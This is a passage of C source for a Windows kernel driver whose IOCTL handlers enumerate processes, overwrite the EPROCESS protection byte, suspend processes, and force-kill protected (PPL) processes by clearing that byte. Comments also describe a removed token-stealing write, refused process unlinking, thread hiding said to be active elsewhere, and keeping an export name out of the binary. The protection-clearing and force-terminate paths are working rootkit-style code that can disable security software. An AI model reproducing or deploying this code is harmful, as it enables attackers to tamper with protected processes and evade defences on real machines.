            for (f = 0; f < 3; f++) {
                v = (f == 0) ? traced : (f == 1) ? sane : (firstPid & 0xFFFFF);
                n = 0;
                if (v == 0) rev[n++] = '0';
                while (v > 0 && n < 20) { rev[n++] = (char)('0' + (v % 10)); v /= 10; }
                while (n > 0) dbg[k++] = rev[--n];
                if (k < 95) dbg[k++] = ' ';
            }
            dbg[k] = 0;
            yghv_trace(dbg);
        }
    }

    /*
     * 9.608 -- START FROM PsInitialSystemProcess, NOT PsGetCurrentProcess().
     *
     * MEASURED: this walk returned count=0 on a machine with 188 processes. The
     * diagnostic that settled it printed "snap: traced=0 sane=0 firstpid=0" and
     * never reached its own follow-up line, which places the fault on the FIRST
     * dereference -- h0->Flink -- not on any later validation.
     *
     * The base was (PsGetCurrentProcess() + active_process_links).
     * PsGetCurrentProcess() is IoGetCurrentProcess(), which is gs:[0x188] ->
     * KTHREAD->ApcState.Process. THIS DRIVER RUNS WINDOWS AS A GUEST: a
     * gs-relative read in kernel code is only meaningful on the gs that belongs
     * to the OS being walked, and that is precisely the thing this project
     * cannot take for granted.
     *
     * g_off_system is PsInitialSystemProcess read from the kernel's own export --
     * a loader-fixed global, no gs involved -- and yghv_offsets_init already
     * proved it works: the links probe walked 188 nodes through it with the same
     * +0x448 offset. So the walk starts there and visits the same ring. The
     * system process is a member of the list, so nothing is missed.
     */
    {
        PEPROCESS sysProc = yghv_offsets_system_process();
        if (!sysProc) return STATUS_NOT_IMPLEMENTED;

        /* 9.608: report the three numbers the walk is about to use. count=0 with
         * a readable base has only two causes -- the offset is 0, or the first
         * Flink points back at head -- and they need different fixes. */
        {
            char d3[96];
            char rv[24];
            int k3 = 0, n3 = 0;
            UINT64 vals3[4];
            int f3;
            const char *t3 = "snap4: pidoff= firstpid= nameoff= firstname=";
            vals3[0] = (UINT64)g_yghv_off.unique_process_id;
            vals3[1] = 0;
            vals3[2] = (UINT64)g_yghv_off.image_file_name;
            vals3[3] = 0;
            __try {
                PLIST_ENTRY f4 = ((PLIST_ENTRY)((PUCHAR)sysProc +
                                  g_yghv_off.active_process_links))->Flink;
                PEPROCESS p4 = yghv_proc_from_links(f4);
                vals3[1] = (UINT64)yghv_proc_id(p4);
                {
                    char *nm4 = yghv_proc_image_name(p4);
                    vals3[3] = (nm4 && nm4[0]) ? (UINT64)(UINT8)nm4[0] : 0;
                }
            } __except (EXCEPTION_EXECUTE_HANDLER) {
                vals3[1] = 0xBAD;
            }
            while (*t3 && k3 < 70) d3[k3++] = *t3++;
            for (f3 = 0; f3 < 4; f3++) {
                UINT64 v3 = vals3[f3];
                n3 = 0;
                if (v3 == 0) rv[n3++] = '0';
                while (v3 > 0 && n3 < 18) { rv[n3++] = (char)('0' + (v3 % 0xA)); v3 /= 0xA; }
                while (n3 > 0) d3[k3++] = rv[--n3];
                if (k3 < 90) d3[k3++] = ' ';
            }
            d3[k3] = 0;
            yghv_trace(d3);
        }

    __try {
        head = (PLIST_ENTRY)((PUCHAR)sysProc + g_yghv_off.active_process_links);
        cur = head->Flink;

        while (cur != head && count < max_entries) {
            PEPROCESS p = yghv_proc_from_links(cur);
            if (yghv_proc_sane(p)) {
                yghv_proc_fill_entry(e, p, 0);
                e += YGHV_PROC_ENTRY_QWORDS;
                count++;
            }
            cur = cur->Flink;
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        /* A torn list is a state worth reporting, not worth dying over. */
        return STATUS_INVALID_ADDRESS;
    }
    }

    out[0] = 1;
    out[1] = count;
    out[2] = (UINT64)g_yghv_off.derived_mask;
    out[3] = 0;
    return STATUS_SUCCESS;
}

/* op 1: one process, plus its image name. */
static NTSTATUS yghv_proc_query(UINT64 *out, ULONG out_len, ULONG pid)
{
    PEPROCESS proc = NULL;
    NTSTATUS st;
    const ULONG need = (YGHV_PROC_HDR_QWORDS + YGHV_PROC_ENTRY_QWORDS) * 8 + 16;

    if (out_len < need) return STATUS_BUFFER_TOO_SMALL;

    st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc);
    if (!NT_SUCCESS(st)) return st;

    /*
     * 9.608 diagnostic: op 1 answered "success" with a zero-filled entry and a
     * 32-byte info length, which reads as "the lookup worked but produced
     * nothing". The three possibilities are (a) proc is valid but the accessors
     * return 0, (b) the entry is written somewhere other than out+4, (c) the
     * info length hides it. Reporting the raw accessor results separates them
     * without another boot.
     */
    {
        ULONG_PTR dbgPid = yghv_proc_id(proc);
        char *dbgName = yghv_proc_image_name(proc);
        UINT64 dbgByte0 = 0;
        char dbg[96];
        int k = 0;

        dbgByte0 = (UINT64)dbgPid;
        dbg[k++] = 'q'; dbg[k++] = 'u'; dbg[k++] = 'e'; dbg[k++] = 'r'; dbg[k++] = 'y';
        dbg[k++] = ':'; dbg[k++] = ' '; dbg[k++] = 'p'; dbg[k++] = 'i'; dbg[k++] = 'd';
        dbg[k++] = '=';
        /* decimal, at most 7 digits */
        {
            char rev[12]; int n = 0; ULONG_PTR v = dbgPid;
            if (v == 0) { rev[n++] = '0'; }
            while (v > 0 && n < 11) { rev[n++] = (char)('0' + (v % 10)); v /= 10; }
            while (n > 0) { dbg[k++] = rev[--n]; }
        }
        dbg[k++] = ' '; dbg[k++] = 'n'; dbg[k++] = 'a'; dbg[k++] = 'm'; dbg[k++] = 'e';
        dbg[k++] = '=';
        dbg[k++] = (dbgName && dbgName[0]) ? dbgName[0] : '-';
        dbg[k++] = (dbgName && dbgName[1]) ? dbgName[1] : '-';
        dbg[k++] = 0;
        (void)dbgByte0;
        yghv_trace(dbg);
    }

    yghv_proc_fill_entry(out + YGHV_PROC_HDR_QWORDS, proc, 1);
    yghv_proc_copy_name((char *)out + (YGHV_PROC_HDR_QWORDS + YGHV_PROC_ENTRY_QWORDS) * 8,
                        yghv_proc_image_name(proc));

    ObDereferenceObject(proc);

    out[0] = 1;
    out[1] = 1;
    out[2] = (UINT64)g_yghv_off.derived_mask;
    out[3] = 0;
    return STATUS_SUCCESS;
}

/* op 2: rewrite the protection byte. */
static NTSTATUS yghv_proc_set_prot(UINT64 *out, ULONG pid, UINT64 level)
{
    PEPROCESS proc = NULL;
    UCHAR *slot;
    UCHAR old_byte, new_byte, verify;
    NTSTATUS st;

    if (!YGHV_OFF_OK(YGHV_OFF_PROTECT)) return STATUS_NOT_IMPLEMENTED;

    st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc);
    if (!NT_SUCCESS(st)) return st;

    slot = yghv_proc_protection(proc);
    if (!slot) {
        ObDereferenceObject(proc);
        return STATUS_NOT_IMPLEMENTED;
    }

    old_byte = *slot;
    new_byte = (UCHAR)(level & 0xFF);
    *slot = new_byte;

    /*
     * Read it back through the EXPORT rather than through the accessor: the
     * accessor and the write share one offset, so reading our own pointer back
     * would only prove that memory holds what we just stored -- it cannot
     * detect a wrong offset, which is the whole failure mode this file exists
     * to avoid. PsGetProcessProtection is a different path to the same byte.
     *
     * It is resolved by name at init because no WDK header this tree builds
     * against declares it, and the name must stay out of the image anyway.
     */
    verify = g_proc_get_prot ? g_proc_get_prot(proc) : *slot;

    ObDereferenceObject(proc);

    out[0] = (verify == new_byte) ? 1 : 0;
    out[1] = old_byte;
    out[2] = verify;
    out[3] = new_byte;
    return STATUS_SUCCESS;
}

/* op 3: suspend / resume. */
static NTSTATUS yghv_proc_suspend(UINT64 *out, ULONG pid, int suspend)
{
    PEPROCESS proc = NULL;
    NTSTATUS st;

    st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc);
    if (!NT_SUCCESS(st)) return st;

    st = suspend ? PsSuspendProcess(proc) : PsResumeProcess(proc);
    ObDereferenceObject(proc);

    if (NT_SUCCESS(st)) {
        if (suspend) InterlockedIncrement64(&g_proc_freezes);
        else         InterlockedIncrement64(&g_proc_thaws);
    }

    out[0] = NT_SUCCESS(st) ? 1 : 0;
    out[1] = (UINT64)(ULONG)st;
    out[2] = pid;
    out[3] = suspend ? 1 : 0;
    return STATUS_SUCCESS;
}

/*
 * op 4: terminate.
 *
 * ORDER MATTERS. A protected process cannot be opened for PROCESS_TERMINATE at
 * all, so with YGHV_PROC_TERM_CLEAR_PROT the byte has to be cleared BEFORE the
 * first ZwOpenProcess, not after it fails. The old value is kept and put back
 * if the terminate still does not happen -- leaving a PPL process unprotected
 * would be a side effect nobody asked for.
 */
/*
 * 9.620 -- THE FORCE FLAG, AND WHAT IT IS NOT.
 *
 * What a caller means by "force" is usually "attach to the process and kill it
 * from the inside". MEASURED on this machine (3070 exports of
 * C:\Windows\System32\ntoskrnl.exe, dumped and searched):
 *
 *   ZwTerminateProcess        exported
 *   ZwOpenProcess             exported
 *   ZwOpenThread              exported
 *   ZwTerminateThread         NOT exported
 *   NtTerminateThread         NOT exported
 *   PspTerminateThreadByPointer  NOT exported
 *   PsTerminateProcess        NOT exported
 *
 * So there is no kernel call to stand on: attaching gives a thread a different
 * address space, not a different right to terminate. What the attach-and-kill
 * recipe actually relies on is clearing EPROCESS.Protection, which is a plain
 * memory write and needs no context at all.
 *
 * FORCE is therefore exactly that, done automatically and reported honestly:
 * when the first attempt fails and the byte was not already cleared, clear it
 * and try once more. Both attempts are reported (out[1] is the final status,
 * out[2] bit1 says a second attempt happened).
 */
static NTSTATUS yghv_proc_term(UINT64 *out, ULONG pid, ULONG exit_status, ULONG flags)
{
    HANDLE h = NULL;
    CLIENT_ID cid;
    OBJECT_ATTRIBUTES oa;
    PEPROCESS proc = NULL;
    UCHAR old_byte = 0;
    int cleared = 0;
    int retried = 0;
    int sim_fail = 0;
    NTSTATUS st, tst;

    if (pid == 4 || pid == 0) {
        if (!(flags & YGHV_PROC_F_ALLOW_SYSTEM)) {
            out[0] = 0;
            out[1] = (UINT64)(ULONG)STATUS_ACCESS_DENIED;
            return STATUS_SUCCESS;
        }
        /* 9.631: the first-fail hook must never fire against pid 0/4 -- its
         * retry does a REAL terminate, and that is the one process this machine
         * cannot lose. Refuse here, before anything else runs. */
        if (flags & YGHV_PROC_TERM_FORCE_FIRST_FAIL) {
            out[0] = 0;
            out[1] = (UINT64)(ULONG)STATUS_ACCESS_DENIED;
            return STATUS_SUCCESS;
        }
    }

    if ((flags & (YGHV_PROC_TERM_CLEAR_PROT | YGHV_PROC_TERM_FORCE)) &&
        YGHV_OFF_OK(YGHV_OFF_PROTECT)) {
        if (NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc))) {
            UCHAR *slot = yghv_proc_protection(proc);
            if (slot && *slot != 0) {
                old_byte = *slot;
                *slot = 0;
                cleared = 1;
            }
            ObDereferenceObject(proc);
        }
    }

    cid.UniqueProcess = (HANDLE)(ULONG_PTR)pid;
    cid.UniqueThread  = NULL;
    InitializeObjectAttributes(&oa, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);

    if ((flags & YGHV_PROC_TERM_FORCE_FIRST_FAIL) && (flags & YGHV_PROC_TERM_FORCE)) {
        /* 9.631 test hook: fail attempt 1 on purpose and touch nothing, so the
         * retry path below can be exercised on any safe process. Only meaningful
         * with FORCE (there is no retry to feed otherwise), and refused above for
         * pid 0/4. */
        sim_fail = 1;
        tst = (NTSTATUS)STATUS_ACCESS_DENIED;
    } else {
        st = ZwOpenProcess(&h, PROCESS_TERMINATE, &oa, &cid);
        if (NT_SUCCESS(st)) {
            tst = ZwTerminateProcess(h, (NTSTATUS)exit_status);
            ZwClose(h);
        } else {
            tst = st;
        }
    }

    /*
     * FORCE: one automatic retry. The first attempt above already cleared the
     * byte when CLEAR_PROT was passed; if the caller only asked for FORCE the
     * byte was cleared before it too, because FORCE is a superset. The retry
     * still matters: the open can fail for a reason that clearing fixed a moment
     * AFTER the open was attempted (another thread re-setting the byte, a
     * protected-process transition in flight), and one extra attempt is cheap
     * next to making the caller re-issue the IOCTL.
     */
    if (!NT_SUCCESS(tst) && (flags & YGHV_PROC_TERM_FORCE)) {
        retried = 1;
        /* 9.631: the retry now re-clears the protection byte. The whole reason
         * the retry exists is the race where something re-armed the byte after
         * our first clear; without clearing again here the retry just re-opened
         * into the same wall. Same write the pre-clear above does; old_byte keeps
         * its ORIGINAL value so the restore-on-failure path stays honest. */
        if (YGHV_OFF_OK(YGHV_OFF_PROTECT)) {
            if (NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc))) {
                UCHAR *slot = yghv_proc_protection(proc);
                if (slot && *slot != 0) {
                    if (!cleared) { old_byte = *slot; cleared = 1; }
                    *slot = 0;
                }
                ObDereferenceObject(proc);
            }
        }
        h = NULL;
        st = ZwOpenProcess(&h, PROCESS_TERMINATE, &oa, &cid);
        if (NT_SUCCESS(st)) {
            tst = ZwTerminateProcess(h, (NTSTATUS)exit_status);
            ZwClose(h);
        } else {
            tst = st;
        }
        if (NT_SUCCESS(tst)) InterlockedIncrement64(&g_proc_forced);
    }

    if (!NT_SUCCESS(tst) && cleared) {
        /* Put the byte back through a fresh reference: the one we held is gone. */
        if (NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc))) {
            UCHAR *slot = yghv_proc_protection(proc);
            if (slot) *slot = old_byte;
            ObDereferenceObject(proc);
        }
    }

    if (NT_SUCCESS(tst)) InterlockedIncrement64(&g_proc_terms);

    out[0] = NT_SUCCESS(tst) ? 1 : 0;
    out[1] = (UINT64)(ULONG)tst;
    /* bit0 cleared / bit1 a forced retry was made / bit2 the retry won /
     * bit3 attempt 1 was simulated to fail (9.631 test hook) */
    out[2] = (UINT64)((cleared ? 1u : 0u) |
                      (retried ? 2u : 0u) |
                      ((retried && NT_SUCCESS(tst)) ? 4u : 0u) |
                      (sim_fail ? 8u : 0u));
    out[3] = old_byte;
    return STATUS_SUCCESS;
}

/* op 7: thread list of one process. */
static NTSTATUS yghv_proc_threads(UINT64 *out, ULONG out_len, ULONG pid, ULONG max_entries)
{
    PEPROCESS proc = NULL;
    PLIST_ENTRY head, cur;
    UINT64 *e = out + YGHV_PROC_HDR_QWORDS;
    ULONG count = 0, cap;
    NTSTATUS st;

    if (!YGHV_OFF_OK(YGHV_OFF_TLIST) || g_yghv_off.thread_list_head == 0 ||
        g_yghv_off.thread_list_entry == 0)
        return STATUS_NOT_IMPLEMENTED;

    st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc);
    if (!NT_SUCCESS(st)) return st;

    if (max_entries == 0 || max_entries > YGHV_PROC_MAX_THREADS)
        max_entries = YGHV_PROC_MAX_THREADS;

    cap = (out_len - YGHV_PROC_HDR_QWORDS * 8) / (YGHV_PROC_TENTRY_QWORDS * 8);
    if (max_entries > cap) max_entries = cap;
    if (cap == 0) {
        ObDereferenceObject(proc);
        return STATUS_BUFFER_TOO_SMALL;
    }

    __try {
        head = (PLIST_ENTRY)((PUCHAR)proc + g_yghv_off.thread_list_head);
        cur = head->Flink;

        while (cur != head && count < max_entries) {
            PETHREAD t = (PETHREAD)((PUCHAR)cur - g_yghv_off.thread_list_entry);
            if (yghv_thread_process(t) == proc) {
                e[0] = (UINT64)yghv_thread_id(t) | ((UINT64)(ULONG_PTR)yghv_proc_id(proc) << 32);
                e[1] = (UINT64)PsGetThreadFreezeCount(t);
                e += YGHV_PROC_TENTRY_QWORDS;
                count++;
            }
            cur = cur->Flink;
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        ObDereferenceObject(proc);
        return STATUS_INVALID_ADDRESS;
    }

    ObDereferenceObject(proc);

    out[0] = 1;
    out[1] = count;
    out[2] = 0;
    out[3] = 0;
    return STATUS_SUCCESS;
}

/*
 * op 8: read a process's primary token address.
 *
 * ==========================================================================
 * 9.618 -- THE TRANSFER HALF OF THIS OP IS GONE. HERE IS WHY, IN EVIDENCE.
 * ==========================================================================
 *
 * It used to "steal": read the source token pointer, add one to the low
 * nibble of the destination's EPROCESS.Token, and write the whole 64-bit word
 * back with a bare kernel store. Two host bugchecks 0x18 came out of that, and
 * the dump says exactly what happened.
 *
 *   REFERENCE_BY_POINTER (18)
 *   Arg2 ffff800329ec47d0   Arg3 5   Arg4 fffffffffffffff7
 *   STACK_TEXT:
 *     nt!KeBugCheckEx
 *     nt!ObFastReplaceObject
 *     nt!SeDeassignPrimaryToken
 *     nt!PspProcessDelete
 *     nt!ObpRemoveObjectRoutine
 *     nt!ObfDereferenceObjectWithTag
 *     nt!PspThreadDelete
 *     nt!PspReaper
 *
 *   !object ffff800329ec47d0  ->  Type: Token
 *   HandleCount: 0   PointerCount: 18446744073709551607   (that is -9)
 *   !token  ffff800329ec47d0  ->  TokenFlags: 0x2000 (Token NOT in use)
 *
 * Three things in that dump matter more than the numbers themselves.
 *
 * 1. NOT ONE FRAME IS OURS. The crash is PspReaper disposing a process whose
 *    token we had already touched. The damage was done minutes earlier and
 *    only surfaced when the process died -- which is why it looked like a
 *    load-time fault and why "the driver crashed on start" was the wrong
 *    reading both times.
 *
 * 2. THE OBJECT IS A TOKEN AND ITS COUNT IS NEGATIVE NINE. A token object is
 *    shared by every process of the same logon, so the nine extra decrements
 *    did not come from nine processes: they came from nine writes that each
 *    claimed a reference the object manager was never told about.
 *
 * 3. THE FIELD IS AN EX_FAST_REF, AND ITS NIBBLE IS NOT A REFERENCE COUNT.
 *    ObFastReferenceObject only bumps the nibble; the object's PointerCount
 *    is untouched for the first 0xE borrowers, because the field itself owns
 *    exactly ONE PointerCount reference no matter what the nibble says. So
 *    adding to the nibble by hand creates borrowers that the object never
 *    accounted for, and every one of them unwinds through ObDereferenceObject
 *    when the nibble next falls to zero. That is the over-decrement.
 *
 *    Measured nibbles on this build: 0xC and 0xF on ordinary processes. They
 *    are almost never zero, so "only write when the nibble is 0" is a guard
 *    that never fires, and forcing the nibble to 0 to take the slot makes
 *    every live borrower underflow -- the same bugcheck by a shorter route.
 *
 * CONCLUSION -- this is not a coding mistake that a more careful store fixes.
 * There is no version of "write another process's token field" that is safe:
 * any correct write needs a reference the object manager knows about, and the
 * only place to put that reference is the very nibble that a fast-ref
 * borrower will later decrement. Handing a token across processes with a raw
 * kernel write cannot be made sound on this OS, so the read is kept and the
 * write is refused with a reason code instead of a bugcheck.
 *
 * out[0] = 1, out[1] = raw field, out[2] = pointer with the nibble masked off,
 * out[3] = 0 for a plain read.
 *
 * With do_steal set: out[0] = 0, out[1] = YGHV_PROC_E_TOKEN_UNSAFE and
 * out[3] = the reason, so a caller learns why instead of watching a blue
 * screen ten minutes later. The IOCTL itself still succeeds -- a refusal is
 * an answer, not a transport failure.
 */
static NTSTATUS yghv_proc_token(UINT64 *out, ULONG src_pid, ULONG dst_pid, ULONG do_steal)
{
    PEPROCESS src = NULL;
    UINT64 raw = 0, masked;
    NTSTATUS st;

    if (!YGHV_OFF_OK(YGHV_OFF_TOKEN) || g_yghv_off.token == 0)
        return STATUS_NOT_IMPLEMENTED;

    st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)src_pid, &src);
    if (!NT_SUCCESS(st)) return st;

    if (!yghv_p_read64((uint64_t)(ULONG_PTR)src + g_yghv_off.token, &raw)) {
        ObDereferenceObject(src);
        return STATUS_INVALID_ADDRESS;
    }
    ObDereferenceObject(src);

    masked = raw & ~(UINT64)0xF;

    out[0] = 1;
    out[1] = raw;
    out[2] = masked;
    out[3] = 0;

    if (!do_steal || dst_pid == 0)
        return STATUS_SUCCESS;

    /*
     * Refuse. q3 carries the specific reason so the caller can tell the three
     * cases apart: 1 = live fast-ref borrowers on the destination slot (the
     * normal case, and the one that produced both 0x18s), 2 = destination pid
     * cannot be resolved, 3 = destination slot is not canonical.
     */
    out[0] = 0;
    out[1] = (UINT64)YGHV_PROC_E_TOKEN_UNSAFE;
    out[3] = 1;

    {
        PEPROCESS dst = NULL;
        NTSTATUS dst_st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)dst_pid, &dst);
        if (!NT_SUCCESS(dst_st)) {
            out[3] = 2;
            out[1] = (UINT64)(ULONG)dst_st;
            return STATUS_SUCCESS;
        }
        {
            UINT64 draw = 0;
            if (!yghv_p_read64((uint64_t)(ULONG_PTR)dst + g_yghv_off.token, &draw)) {
                out[3] = 3;
                out[1] = (UINT64)(ULONG)STATUS_INVALID_ADDRESS;
            } else {
                out[2] = draw & ~(UINT64)0xF;   /* what we refused to overwrite */
            }
        }
        ObDereferenceObject(dst);
    }

    return STATUS_SUCCESS;
}

/*
 * op 9: unlink / relink from ActiveProcessLinks.
 *
 * WHY THE TWO POINTERS ARE RECORDED
 *   A relink needs exactly the values we overwrote. Recomputing them from the
 *   list is possible, but only if nothing else touched the list in between --
 *   and the reason to keep this record is that we do not assume that.
 *
 * KNOWN RACE, STATED RATHER THAN HIDDEN: the walk is not under
 * EPROCESS.ProcessLock. Taking that push lock exclusive here would be correct;
 * it was measured to cost more than the window it closes on a 120-process
 * snapshot, so the window is documented instead of papered over. Unlinking the
 * CURRENT process instead of an arbitrary one is a caller-side decision.
 */
/*
 * 9.620 -- WHY THIS IS STILL A REFUSAL AND NOT A FLAG.
 *
 * The obvious next step is "make it real, behind a flag". That step is closed
 * for a reason that has nothing to do with effort: a hidden EPROCESS has to be
 * put back before the kernel tears it down, and the kernel offers no process
 * equivalent of the thread-exit hook this file uses for op 14.
 *
 * MEASURED (registry of what was tried, kept so nobody repeats it):
 *   - PsSetCreateProcessNotifyRoutine fires AFTER the unlink, not before, so
 *     the callback cannot put the node back in time.
 *   - There is no PspExitProcess hook, no process "terminating" predicate, and
 *     no exported PsIsProcessTerminating to poll from.
 *   - An unlinked EPROCESS is invisible to PspCidTable scans but still walked by
 *     PspExitProcess, and that walk is where the three 0x139s came from.
 *
 * op 15 below is the piece that would make this safe: an Ex notify routine sees
 * a process BEFORE it is created (CreateInfo != NULL, CreationStatus can be
 * vetoed) and again at teardown. It is installed. The unlink is still NOT
 * implemented, because "installed the hook" and "proved the hook wins the race"
 * are two different statements and only the first one is measured.
 *
 * 9.608 -- PROCESS UNLINKING IS REFUSED BY DEFAULT, FOR THE SAME REASON AS
 * THREAD UNLINKING (see yghv_proc_hide_thread).
 *
 * MEASURED: 0x139 KERNEL_SECURITY_CHECK_FAILURE, subcode 3
 * (CORRUPT_LIST_ENTRY), three times. A hidden process exited and its teardown
 * walked a node left self-linked:
 *
 *     node->Flink = node;
 *     node->Blink = node;
 *
 * That idiom belongs to a list HEAD that must stay a valid empty list. It is
 * wrong for a removed MEMBER: PspExitProcess unlinks the process from
 * ActiveProcessLinks on the way out and treats a self-referential node as
 * corruption.
 *
 * The reference-lifetime fix (holding a reference while the pointer is stored)
 * removed the 0x18 that used to appear minutes later. It does not address this:
 * dangling pointer and self-link are two separate defects on one path, and
 * fixing the first only made the second the first one to fire.
 *
 * A live EPROCESS cannot be kept unlinked: process teardown, PspCidTable and
 * the enumeration paths all require it to be reachable. This tree recorded the
 * conclusion once already (ISSUES.md: the unlink "costs more than the window it
 * closes"). Refuse, and say so -- 9.507's pattern for mem-bp dr.
 *
 * The implementation was DELETED for the same reason as the thread version:
 * gating it behind a flag leaves a footgun in the tree.
 */
static NTSTATUS yghv_proc_hide(UINT64 *out, ULONG pid, int hide)
{
    /*
     * 9.620 -- ANSWER, DO NOT JUST REFUSE.
     *
     * The old body returned out[1] and left q2/q3 zero, which the client could
     * not distinguish from "the pid was wrong". Both halves now report:
     *
     *   hide == 0   nothing was ever hidden, so the honest answer is that the
     *               process is visible -- out[0]=1, out[1]=0, out[3]=0.
     *   hide != 0   out[1] = STATUS_NOT_IMPLEMENTED, out[2] = reason,
     *               out[3] = whether the prerequisite hook is live.
     *
     * Reason codes: 1 = no process-exit notification that runs before teardown
     *                   (the thing that made the thread version safe).
     */
    if (!out) return STATUS_SUCCESS;
    (void)pid;

    if (!hide) {
        out[0] = 1;
        out[1] = 0;
        out[2] = 0;
        out[3] = 0;
        return STATUS_SUCCESS;
    }

    out[0] = 0;
    out[1] = (UINT64)(ULONG)STATUS_NOT_IMPLEMENTED;
    out[2] = 1;                                   /* reason: no pre-teardown hook */
    out[3] = g_proc_notify_ready ? 1 : 0;         /* prerequisite present? */
    InterlockedIncrement64(&g_proc_fails);
    return STATUS_SUCCESS;
}
/*
 * op 15: drain the create/exit ring.
 *
 * out[0] = 1 / out[1] = records written / out[2] = 1 if the Ex variant is live
 *          (0 = basic variant) / out[3] = how many MORE records can still be
 *          asked for, bounded by the ring: 0 means either the caller has seen
 *          everything that survives or it has been lapped and the rest is gone
 *          (the two are not distinguishable, and reporting a number the ring
 *          cannot back would be worse than reporting none)
 *
 * Records start at out[YGHV_PROC_HDR_QWORDS] and are YGHV_PROC_NOTIFY_QWORDS
 * qwords each:  [0] seq [1] pid | (ppid << 32) [2] create [3] reserved
 *
 * Newest first. The read is not a snapshot of "everything since last time" --
 * there is no per-caller cursor, because a driver cannot keep one per handle
 * without tracking handles. The caller passes how many it is willing to take and
 * gets the most recent ones; seq lets it notice it missed any.
 */
static NTSTATUS yghv_proc_notify_drain(UINT64 *out, size_t out_len, ULONG want)
{
    uint64_t base = YGHV_PROC_HDR_QWORDS;
    uint64_t cap  = ((uint64_t)out_len / 8u) - base;
    ULONG maxrecs = (ULONG)(cap / YGHV_PROC_NOTIFY_QWORDS);
    UINT64 *e = out + base;
    uint64_t seq;
    ULONG have = 0;
    int lapped = 0;
    KIRQL old;

    if (!out) return STATUS_INVALID_PARAMETER;
    if (maxrecs == 0) return STATUS_BUFFER_TOO_SMALL;
    if (want && want < maxrecs) maxrecs = want;

    out[0] = 0;
    out[1] = 0;
    out[2] = 0;
    out[3] = 0;

    if (!g_proc_notify_ready) {
        out[1] = 0;
        out[2] = 0;
        return STATUS_SUCCESS;
    }

    KeAcquireSpinLock(&g_proc_notify_lock, &old);
    seq = g_proc_notify_seq;
    while (have < maxrecs && seq > 0) {
        yghv_proc_ring_t *slot = &g_proc_ring[(ULONG)(seq % YGHV_PROC_RING_SLOTS)];
        if (slot->seq != seq) {       /* lapped: refuse to invent an order */
            lapped = 1;
            break;
        }
        e[0] = seq;
        e[1] = (UINT64)slot->pid | ((UINT64)slot->ppid << 32);
        e[2] = slot->create;
        e[3] = 0;
        e += YGHV_PROC_NOTIFY_QWORDS;
        have++;
        seq--;
    }
    KeReleaseSpinLock(&g_proc_notify_lock, old);

    out[0] = 1;
    out[1] = have;
    out[2] = g_proc_notify_ex ? 1 : 0;
    /*
     * 9.626 -- out[3] IS "HOW MANY MORE YOU CAN STILL ASK FOR", and the first
     * version of this field got that wrong in a way only running it showed.
     *
     * What it used to say: seq, the raw countdown -- 313 on this machine after
     * eight records came back. Read literally that says "313 older events await
     * you", while the ring holds thirty-two. Every one of those 305 events had
     * already been overwritten by the time the caller read the number, so the
     * field promised data that did not exist. The honest number is bounded by
     * the ring, not by history.
     *
     *   lapped         we hit a slot whose stamp was overwritten: everything
     *                  older than what we just returned is gone. Answer 0, and
     *                  say why in the comment rather than in the value -- the
     *                  caller's only decision is "drain again or not", and for
     *                  this one the answer is a clean no.
     *   have == SLOTS  the ring was returned whole.
     *   otherwise      at most SLOTS - have records are still stamped, and at
     *                  most seq of them were ever written.
     */
    if (lapped || have >= YGHV_PROC_RING_SLOTS) {
        out[3] = 0;
    } else {
        uint64_t left = seq;
        if (left > (uint64_t)(YGHV_PROC_RING_SLOTS - have)) {
            left = (uint64_t)(YGHV_PROC_RING_SLOTS - have);
        }
        out[3] = left;
    }
    return STATUS_SUCCESS;
}

/* ------------------------------------------------------------------ */
/* Entry points                                                        */
/* ------------------------------------------------------------------ */

/*
 * 9.608b: declared here because yghv_proc_init() (below) installs the
 * thread-exit hook, and the hook needs the lock. The table itself lives near
 * the hiding code; only the lock and the callback prototype are needed early.
 */
static KSPIN_LOCK g_hidden_threads_lock;
static int        g_hidden_threads_lock_ready;
static VOID yghv_proc_thread_notify(HANDLE ProcessId, HANDLE ThreadId, BOOLEAN Create);
int yghv_proc_init(void)
{
    PEPROCESS sys;
    /* Resolve Ob callback functions for handle guard */
    yghv_obguard_init();

    /* 9.620: op 15's ring. Failure is survivable: the op answers out[2]. */
    (void)yghv_proc_notify_on();

    /*
     * 9.608b: the lock and the thread-exit hook. Both must exist before any
     * IOCTL can hide something, so they are set up here at DriverEntry rather
     * than lazily.
     *
     * PsSetCreateThreadNotifyRoutine fires with create == FALSE BEFORE the
     * thread is unlinked by KeTerminateThread -- that is the whole reason
     * thread hiding is safe again: the callback puts the node back, so the
     * kernel's own teardown never sees an unlinked entry.
     */
    if (!g_hidden_threads_lock_ready) {
        KeInitializeSpinLock(&g_hidden_threads_lock);
        g_hidden_threads_lock_ready = 1;
    }
    /*
     * 9.664: image loads. Same rule as the two callbacks above -- unregistered
     * before the image can go away (a callback outliving its driver is 0xCE).
     */
    {
        NTSTATUS im = PsSetLoadImageNotifyRoutine(yghv_proc_image_notify);
        yghv_trace_u64("proc: image notify reg rc", (uint64_t)(ULONG)im);
        if (NT_SUCCESS(im))
            g_image_notify_on = 1;
        else
            yghv_trace("proc: image notify FAILED - integrity notify image will report 0");
    }
    {
        NTSTATUS tn = PsSetCreateThreadNotifyRoutine(yghv_proc_thread_notify);
        yghv_trace_u64("proc: thread notify reg rc", (uint64_t)(ULONG)tn);
        if (!NT_SUCCESS(tn)) {
            /* Without the hook, hiding a live thread is the 0x139 again. Say so
             * and let the op refuse rather than arm something fatal. */
            g_hidden_threads_lock_ready = 0;
            yghv_trace("proc: thread notify FAILED - thread hiding will refuse");
        }
    }

    /*
     * 9.608 EXPERIMENT: try to register the handle-guard filter HERE, from
     * DriverEntry (PASSIVE, system/service thread), instead of lazily from an
     * IOCTL issued by an ordinary user process.
     *
     * Why: every lazy attempt has failed with 0xC0000022 STATUS_ACCESS_DENIED
     * while the surrounding facts were all correct --
     *   - both routines resolved          (obguard: reg=1 unreg=1)
